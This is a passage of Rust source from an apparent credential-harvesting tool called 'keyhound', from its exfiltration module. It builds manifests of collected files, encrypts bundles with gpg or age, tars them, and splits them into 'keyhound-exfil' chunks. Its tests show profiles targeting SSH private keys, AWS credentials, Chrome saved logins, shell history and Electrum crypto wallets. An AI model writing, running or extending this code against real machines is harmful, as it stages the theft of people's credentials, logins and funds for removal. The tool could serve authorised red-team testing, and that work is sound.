        "source_path,bundle_path,sha256,size,modified_unix,mode,profiles,finding_count,max_severity,rule_ids,also_at\n",
    );
    for item in &manifest.items {
        let rules = item.findings.rule_ids.join("|");
        let also = item.also_at.join("|");
        let profiles = item.profiles.join("|");
        let sev = item.findings.max_severity.map(|s| s.as_str()).unwrap_or("");
        let fields = [
            item.source_path.clone(),
            item.bundle_path.clone(),
            item.sha256.clone(),
            item.size.to_string(),
            item.modified_unix
                .map(|v| v.to_string())
                .unwrap_or_default(),
            item.mode.map(|v| format!("{v:o}")).unwrap_or_default(),
            profiles,
            item.findings.count.to_string(),
            sev.to_string(),
            rules,
            also,
        ];
        out.push_str(
            &fields
                .iter()
                .map(|f| csv_field(f))
                .collect::<Vec<_>>()
                .join(","),
        );
        out.push('\n');
    }
    out
}

fn encrypt_with_gpg(path: &Path, recipient: &str) -> Result<PathBuf> {
    let out = PathBuf::from(format!("{}.gpg", path.display()));
    let status = Command::new("gpg")
        .args(["--batch", "--yes", "--encrypt", "--recipient", recipient])
        .arg("--output")
        .arg(&out)
        .arg(path)
        .status()
        .context("failed to run gpg (is it installed?)")?;
    if !status.success() {
        bail!("gpg exited with {status}");
    }
    Ok(out)
}

fn encrypt_with_age(path: &Path, recipient: &str) -> Result<PathBuf> {
    let out = PathBuf::from(format!("{}.age", path.display()));
    let status = Command::new("age")
        .args(["--encrypt", "--recipient", recipient, "--output"])
        .arg(&out)
        .arg(path)
        .status()
        .context("failed to run age (is it installed?)")?;
    if !status.success() {
        bail!("age exited with {status}");
    }
    Ok(out)
}

fn write_tar_gz(src: &Path, dest: &Path) -> Result<()> {
    let file =
        fs::File::create(dest).with_context(|| format!("failed to create {}", dest.display()))?;
    let enc = flate2::write::GzEncoder::new(file, flate2::Compression::default());
    let mut tar = tar::Builder::new(enc);
    tar.append_dir_all(".", src)
        .with_context(|| format!("failed to archive {}", src.display()))?;
    let enc = tar.into_inner().context("failed to finish tar archive")?;
    enc.finish().context("failed to finish gzip stream")?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(dest, fs::Permissions::from_mode(0o600))?;
    }
    Ok(())
}

fn split_file(path: &Path, chunk_size: u64, out_dir: &Path) -> Result<Vec<PathBuf>> {
    if chunk_size == 0 {
        bail!("--split size must be greater than zero");
    }
    let mut file =
        fs::File::open(path).with_context(|| format!("failed to open {}", path.display()))?;
    let mut parts = Vec::new();
    let mut buf = vec![0u8; 1024 * 1024];
    let mut index = 0usize;
    let source_name = path
        .file_name()
        .map(|s| s.to_string_lossy().into_owned())
        .unwrap_or_else(|| "keyhound-exfil".into());
    loop {
        let part_path = out_dir.join(format!("{source_name}.part-{index:03}"));
        let mut out = fs::File::create(&part_path)
            .with_context(|| format!("failed to create {}", part_path.display()))?;
        let mut written = 0u64;
        while written < chunk_size {
            let want = (chunk_size - written).min(buf.len() as u64) as usize;
            let n = file.read(&mut buf[..want])?;
            if n == 0 {
                break;
            }
            out.write_all(&buf[..n])?;
            written += n as u64;
        }
        out.flush()?;
        if written == 0 {
            fs::remove_file(&part_path).ok();
            break;
        }
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(&part_path, fs::Permissions::from_mode(0o600))?;
        }
        parts.push(part_path);
        index += 1;
        if written < chunk_size {
            break;
        }
    }
    let mut index_lines = Vec::new();
    for part in &parts {
        let (sha, size) = hash_file(part)?;
        index_lines.push(serde_json::json!({
            "path": part.file_name().map(|s| s.to_string_lossy().into_owned()).unwrap_or_default(),
            "size": size,
            "sha256": sha,
        }));
    }
    let index = serde_json::json!({
        "source": path.file_name().map(|s| s.to_string_lossy().into_owned()).unwrap_or_default(),
        "chunk_size": chunk_size,
        "parts": index_lines,
    });
    write_bytes(
        &out_dir.join("keyhound-exfil.parts.json"),
        &serde_json::to_vec_pretty(&index)?,
        true,
    )?;
    Ok(parts)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn profile_matching_is_component_aware() {
        assert!(ExfilProfile::Creds.matches_path(Path::new("/home/a/.ssh/id_ed25519")));
        assert!(ExfilProfile::Creds.matches_path(Path::new("/home/a/.aws/credentials")));
        assert!(ExfilProfile::Browser.matches_path(Path::new(
            "/home/a/.config/google-chrome/Default/Login Data"
        )));
        assert!(ExfilProfile::History.matches_path(Path::new("/home/a/.zsh_history")));
        assert!(ExfilProfile::Wallet
            .matches_path(Path::new("/home/a/.config/Electrum/wallets/default")));
        assert!(!ExfilProfile::Creds.matches_path(Path::new("/home/a/src/main.rs")));
        // A directory name only matches as a whole component.
        assert!(!ExfilProfile::Creds.matches_path(Path::new("/home/a/notssh/file.txt")));
    }

    #[test]
    fn safe_relative_never_escapes() {
        let root = Path::new("/home/a");
        assert_eq!(
            safe_relative(root, Path::new("/home/a/.ssh/id_rsa")),
            Path::new(".ssh/id_rsa")
        );
        assert_eq!(
            safe_relative(root, Path::new("/home/a/../../etc/shadow")),
            Path::new("etc/shadow")
        );
    }

    #[test]
    fn rfc3339_known_values() {
        assert_eq!(rfc3339(0), "1970-01-01T00:00:00Z");
        assert_eq!(rfc3339(1_700_000_000), "2023-11-14T22:13:20Z");
    }
}
